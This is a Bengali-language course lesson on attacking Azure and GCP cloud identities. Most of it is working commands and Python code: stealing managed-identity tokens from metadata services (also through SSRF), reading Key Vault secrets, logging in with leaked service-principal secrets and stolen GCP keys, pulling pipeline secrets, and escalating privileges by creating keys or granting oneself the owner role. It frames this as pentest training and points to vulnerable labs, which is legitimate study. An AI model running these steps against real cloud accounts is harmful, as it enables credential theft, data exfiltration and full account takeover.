# ক্লাস ১৭: Azure ও GCP Hacking — Cloud Identity Attacks 🔵🟡

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Cloud basics, Active Directory নাম্বার, Linux

---

## 🎯 এই ক্লাসে যা শিখবেন

- Azure AD (Entra ID) attacks
- Azure App Registration abuse
- Azure Managed Identity exploitation
- GCP IAM ও Service Account attacks
- Cloud Storage bucket misconfiguration
- Cross-cloud attack paths

---

## ১. Azure Architecture (Attacker দৃষ্টিকোণ)

```
Azure Hierarchy:
├── Azure AD Tenant (Identity layer)
│   ├── Users, Groups
│   ├── Service Principals (App identities)
│   ├── Managed Identities (VM/Resource identities)
│   └── Roles (RBAC)
│
├── Management Groups
│   └── Subscriptions
│       └── Resource Groups
│           └── Resources (VMs, Storage, etc.)

Attack Paths:
├── Credential theft → Azure AD user compromise
├── App registration → Service Principal abuse
├── Managed Identity → resource access via IMDS
├── Azure DevOps → pipeline credential theft
└── Storage account → data exfiltration
```

---

## ২. Azure Reconnaissance

```bash
# Azure CLI (az) setup:
az login
az account show  # current subscription
az account list  # all subscriptions

# ─── Resource Enumerate করুন ────────────────────────────
az resource list --output table
az vm list --output table
az storage account list
az keyvault list

# ─── User ও Role Enumerate ───────────────────────────────
az ad user list --output table
az ad group list
az role assignment list --all --output table
az role definition list | grep -i "privileged\|admin"

# ─── Automated: ROADtools ─────────────────────────────────
pip3 install roadrecon
roadrecon auth -u user@tenant.com -p password
roadrecon gather
roadrecon gui  # Web UI তে সব দেখুন!

# ─── PowerZure ────────────────────────────────────────────
# github.com/hausec/PowerZure
Import-Module PowerZure
Show-AzureCurrentUser
Get-AzureTargets

# ─── BloodHound for Azure (AzureHound) ───────────────────
# github.com/BloodHoundAD/AzureHound
./azurehound -u user@tenant.com -p password list -t tenantID
# → BloodHound তে import করুন → attack paths visualize!
```

---

## ৩. Azure AD ও Managed Identity

```python
# Managed Identity = Azure resource (VM, Function) এর identity
# IMDS endpoint: http://169.254.169.254/metadata/identity/oauth2/token

import requests

# Azure IMDS থেকে token:
def get_azure_imds_token(resource="https://management.azure.com/"):
    response = requests.get(
        "http://169.254.169.254/metadata/identity/oauth2/token",
        params={"api-version": "2018-02-01", "resource": resource},
        headers={"Metadata": "true"},  # Azure specific header!
        timeout=5
    )
    return response.json()

# VM তে (বা SSRF দিয়ে):
token_data = get_azure_imds_token()
access_token = token_data["access_token"]
tenant_id = token_data["tenant_id"]
print(f"[+] Azure Access Token: {access_token[:30]}...")

# Token দিয়ে Azure Management API call:
headers = {"Authorization": f"Bearer {access_token}"}

# Subscription list:
r = requests.get(
    "https://management.azure.com/subscriptions?api-version=2020-01-01",
    headers=headers
)
print(r.json())

# Key Vault secrets (যদি permission থাকে):
vault_token = get_azure_imds_token("https://vault.azure.net")["access_token"]
kv_headers = {"Authorization": f"Bearer {vault_token}"}
secrets = requests.get(
    "https://my-keyvault.vault.azure.net/secrets?api-version=7.3",
    headers=kv_headers
)
```

---

## ৪. Azure App Registration Abuse

```bash
# App Registration = Azure AD তে registered application
# Client Secret বা Certificate দিয়ে authenticate করে

# ─── Leaked App Secret খুঁজুন ───────────────────────────
# GitHub, Slack, Jira, config files এ:
AZURE_CLIENT_ID="xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"
AZURE_CLIENT_SECRET="abcdefg.abcdefg~abcdefg"
AZURE_TENANT_ID="xxxxxxxx-..."

# ─── Service Principal Login করুন ─────────────────────────
az login --service-principal \
  --username $CLIENT_ID \
  --password $CLIENT_SECRET \
  --tenant $TENANT_ID

# ─── Graph API দিয়ে সব User দেখুন ────────────────────────
# যদি User.ReadAll permission থাকে:
az ad user list

# ─── Privilege Escalation paths ──────────────────────────
# যদি AppRoleAssignment.ReadWrite.All → নিজেকে Global Admin!
# যদি RoleManagement.ReadWrite.Directory → Directory Role assign!

# ─── Azure DevOps Pipeline secrets ───────────────────────
# DevOps variable groups এ secrets:
az devops variable-group list --org https://dev.azure.com/ORG --project PROJECT
az devops variable-group variable list --group-id GROUP_ID ...
```

---

## ৫. GCP (Google Cloud Platform) Attacks

```bash
# GCP CLI (gcloud):
gcloud auth activate-service-account --key-file=stolen-key.json
gcloud config set project TARGET_PROJECT

# ─── Enumerate Resources ──────────────────────────────────
gcloud projects list
gcloud compute instances list
gcloud storage buckets list
gcloud iam service-accounts list
gcloud functions list

# ─── GCP IMDS (Compute Engine) ───────────────────────────
# URL: http://metadata.google.internal/computeMetadata/v1/
# Header: Metadata-Flavor: Google (必須!)

curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# → Access token পান!

# SSRF দিয়ে:
curl "https://target.com/ssrf?url=http://metadata.google.internal/computeMetadata/v1/project/project-id" \
  -H "X-Forwarded-For: 169.254.169.254"
# (কিছু server header দিয়ে metadata access করে)

# ─── GCS Bucket Misconfiguration ─────────────────────────
gsutil ls gs://
gsutil ls gs://target-bucket
gsutil cp gs://target-bucket/secrets.env .
# Public bucket: https://storage.googleapis.com/BUCKET_NAME/FILE
```

---

## ৬. GCP IAM Privilege Escalation

```bash
# ─── Service Account Key তৈরি করুন ──────────────────────
# যদি iam.serviceAccountKeys.create permission থাকে:
gcloud iam service-accounts keys create key.json \
  --iam-account=admin@project.iam.gserviceaccount.com

# ─── IAM Policy উপর নিজেকে grant করুন ────────────────────
# যদি resourcemanager.projects.setIamPolicy থাকে:
gcloud projects add-iam-policy-binding PROJECT_ID \
  --member="user:your@email.com" \
  --role="roles/owner"

# ─── Cloud Functions → Source Code Steal ─────────────────
gcloud functions describe FUNCTION_NAME --format=json
# → sourceArchiveUrl → GCS এ source code!

# ─── Cloud Build Secrets ─────────────────────────────────
gcloud builds list --project=PROJECT
gcloud builds log BUILD_ID  # build logs এ credentials?

# ─── Automated: IAM Privilege Escalation ─────────────────
# gcp_scanner: github.com/google/gcp_scanner
# gcpwn: github.com/NetSPI/gcpwn
python3 gcpwn.py -p project-id
```

---

## ৭. Cross-Cloud Attack Scenarios

```
Real Pentesting Scenarios:

Scenario 1: GitHub → AWS
1. Developer GitHub repository এ AWS key leaked
2. aws sts get-caller-identity → valid
3. enumerate-iam.py → S3 read + EC2 describe
4. S3 logs download → application config
5. DB password পান → database access!

Scenario 2: Azure AD → AWS
1. Azure AD compromised (phishing/password spray)
2. Azure DevOps pipelines → AWS credentials
3. aws access → S3/EC2/RDS

Scenario 3: SSRF → IMDS → Cloud PrivEsc
1. Web app SSRF vulnerability
2. IMDS → temporary credentials
3. Role has iam:CreateAccessKey permission
4. Permanent credentials create করুন
5. Full AWS account compromise!

Tools:
├── ScoutSuite: multi-cloud security audit
│   github.com/nccgroup/ScoutSuite
├── Prowler: AWS/Azure/GCP security assessment
├── CloudMapper: AWS visualization
└── Cartography: infrastructure graph
```

---

## ৮. Cloud Pentesting Lab Setup

```bash
# CloudGoat (AWS vulnerable lab):
# github.com/RhinoSecurityLabs/cloudgoat
pip3 install cloudgoat
cloudgoat configure
cloudgoat create vulnerable_lambda  # Lambda scenario
cloudgoat create iam_privesc_by_key_rotation
cloudgoat create cloud_breach_s3

# FLAWS.cloud (free AWS training):
# http://flaws.cloud → beginner
# http://flaws2.cloud → attacker/defender

# Azure Goat (Azure vulnerable lab):
# github.com/ine-labs/AzureGoat
terraform init && terraform apply

# GCP Goat:
# github.com/JOSHUAJEBARAJ/GCP-Goat

# HackTheBox — Cloud tracks:
# Business 2, Cloud 1/2/3
```

---

## ✅ চেকলিস্ট

- [ ] Azure CLI setup ও resource enumerate করেছি
- [ ] Azure IMDS token পেয়েছি (CloudGoat lab)
- [ ] ROADtools দিয়ে Azure AD মেপেছি
- [ ] GCP gcloud CLI ব্যবহার করেছি
- [ ] GCS bucket misconfiguration খুঁজেছি
- [ ] GCP IMDS access করেছি
- [ ] flaws.cloud challenges সম্পন্ন করেছি
- [ ] CloudGoat অন্তত ১টি scenario করেছি

---

[⬅️ Class 16: AWS Pentesting](class-16.md) | [🏠 হোম](README.md) | [➡️ Class 18: Kubernetes Hacking](class-18.md)
